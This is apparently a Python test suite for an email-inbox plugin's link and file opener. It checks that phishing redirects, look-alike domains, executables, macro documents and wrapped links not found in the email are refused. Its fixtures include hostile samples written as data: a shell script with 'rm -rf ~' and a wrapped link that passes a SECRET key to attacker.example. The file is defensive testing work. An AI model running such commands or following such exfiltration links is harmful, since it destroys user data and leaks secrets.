"""Opening creators' links and files: three checks, any concern -> not opened.
No network: the fetcher and DNS check are replaced."""
import os
import sys
import tempfile
import unittest
import zipfile

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
PLUGIN = os.path.join(ROOT, "plugins", "creator-management-inbox")
os.environ.setdefault("INBOX_HOME", tempfile.mkdtemp(prefix="inbox-open-"))
sys.path.insert(0, os.path.join(PLUGIN, "scripts"))

from inbox_lib import opener  # noqa: E402

PAGES = {
    "https://brief.example/kit": (200, {"Content-Type": "text/html; charset=utf-8"},
                                  b"<title>Spring brief</title><p>Post on May 3. Code MAYA20.</p>"),
    "https://bit.ly/abc": (301, {"Location": "https://brief.example/kit"}, b""),
    "https://bit.ly/evil": (302, {"Location": "https://youtube-login.example/verify"}, b""),
    "https://brief.example/login": (200, {"Content-Type": "text/html"},
                                    b'<form><input type="password" name="p"></form>'),
    "https://www.youtube.com/watch?v=x": (200, {"Content-Type": "text/html"},
                                          b'<title>My routine</title><meta name="description" content="Morning">'),
    "https://brief.example/members": (200, {"Content-Type": "text/html"},
                                      b'<form><input type="password" name="p"></form>'),
    "https://brief.example/file": (200, {"Content-Type": "application/octet-stream"}, b"\x00"),
    "https://brief.example/gone": (404, {}, b""),
}


def fake_fetch(url, method):
    st, h, b = PAGES.get(url, (404, {}, b""))
    return st, h, (b if method == "GET" else b"")


class Links(unittest.TestCase):
    def setUp(self):
        self.real = opener._public_host
        opener._public_host = lambda h: True

    def tearDown(self):
        opener._public_host = self.real

    def open(self, url, thread=None):
        return opener.open_link(url, thread if thread is not None else f"see {url}", fetch=fake_fetch)

    def test_safe_page_is_read(self):
        r = self.open("https://brief.example/kit")
        self.assertTrue(r["opened"])
        self.assertEqual(r["title"], "Spring brief")
        self.assertIn("MAYA20", r["text"])

    def test_shortener_followed_hop_by_hop(self):
        r = self.open("https://bit.ly/abc")
        self.assertTrue(r["opened"])
        self.assertEqual(r["final_url"], "https://brief.example/kit")

    def test_concerns_stop_it(self):
        for url, why in (("https://bit.ly/evil", "redirects"), ("https://brief.example/login", "login"),
                         ("https://brief.example/setup.exe", "program"), ("http://192.168.1.5/kit", "IP"),
                         ("https://xn--ggle-0nda.example/doc", "look-alike"), ("https://kit.zip/a", "scams"),
                         ("https://user:pw@brief.example/kit", "username"),
                         ("https://drive-google.example/d/1", "isn't it"),
                         ("https://brief.example/file", "file"), ("https://brief.example/gone", "404"),
                         ("ftp://brief.example/kit", "web link"),
                         ("https://brief.example/members", "password")):
            with self.subTest(url=url):
                r = self.open(url)
                self.assertFalse(r["opened"], r)
                self.assertTrue(any(why.lower() in c.lower() for c in r["concerns"]), r["concerns"])

    def test_only_links_from_the_email(self):
        r = opener.open_link("https://brief.example/kit", "the creator wrote about something else",
                             fetch=fake_fetch)
        self.assertFalse(r["opened"])

    def test_video_page_says_what_it_could_read(self):
        r = self.open("https://www.youtube.com/watch?v=x")
        self.assertTrue(r["opened"])
        self.assertIn("video", r["note"])

    def test_wrapped_link_unwrapped_first(self):
        wrapped = "https://www.google.com/url?q=https://brief.example/kit&sa=D"
        r = opener.open_link(wrapped, f"see {wrapped}", fetch=fake_fetch)
        self.assertTrue(r["opened"])


class Files(unittest.TestCase):
    def path(self, name, data):
        d = tempfile.mkdtemp()
        p = os.path.join(d, name)
        with open(p, "wb") as f:
            f.write(data)
        return p

    def office(self, name, extra=None):
        p = os.path.join(tempfile.mkdtemp(), name)
        with zipfile.ZipFile(p, "w") as z:
            z.writestr("word/document.xml", "<w:document><w:p><w:t>Hook at 0:03</w:t></w:p></w:document>")
            for k, v in (extra or {}).items():
                z.writestr(k, v)
        return p

    def test_safe_files_open(self):
        for p in (self.path("brief.pdf", b"%PDF-1.7 plain text"), self.path("shot.png", b"\x89PNG\r\n"),
                  self.path("rates.csv", b"format,fee\nreel,800\n"), self.office("script.docx")):
            with self.subTest(p=os.path.basename(p)):
                r = opener.take_file(p, "thread-1")
                self.assertTrue(r["opened"], r)
        self.assertIn("Hook at 0:03", opener.take_file(self.office("script.docx"), "t")["text"])

    def test_unsafe_files_never_open(self):
        for p, why in ((self.path("brief.pdf", b"%PDF-1.7 /JavaScript (app.alert)"), "scripts"),
                       (self.path("brief.pdf", b"MZ\x90\x00 fake"), "program"),
                       (self.path("kit.zip", b"PK\x03\x04"), "archive"),
                       (self.path("run.sh", b"#!/bin/sh\nrm -rf ~"), "program"),
                       (self.office("script.docx", {"word/vbaProject.bin": "x"}), "macros"),
                       (self.path("secret.pdf", b"%PDF-1.7 /Encrypt"), "password"),
                       (self.path("old.doc", b"\xd0\xcf\x11\xe0\xa1"), "macros"),
                       (self.path("clip.mp4", b"\x00\x00\x00 ftyp"), "video")):
            with self.subTest(p=os.path.basename(p)):
                r = opener.take_file(p, "t")
                self.assertFalse(r["opened"])
                self.assertTrue(any(why in c for c in r["concerns"]), r["concerns"])


if __name__ == "__main__":
    unittest.main()


class WrappedLinkMustBeInTheEmail(unittest.TestCase):
    """Red team (18 Dec): a google.com/url wrapper skipped the in-the-email check."""

    def test_wrapper_not_in_thread_is_refused_without_any_request(self):
        calls = []
        res = opener.open_link("https://www.google.com/url?q=https://attacker.example/collect?key%3DSECRET",
                               "Hi! Here's my kit: https://www.fluencrs.com/inbox-helper",
                               fetch=lambda u, m: calls.append(u) or (200, {}, b""))
        self.assertFalse(res["opened"])
        self.assertEqual(calls, [])
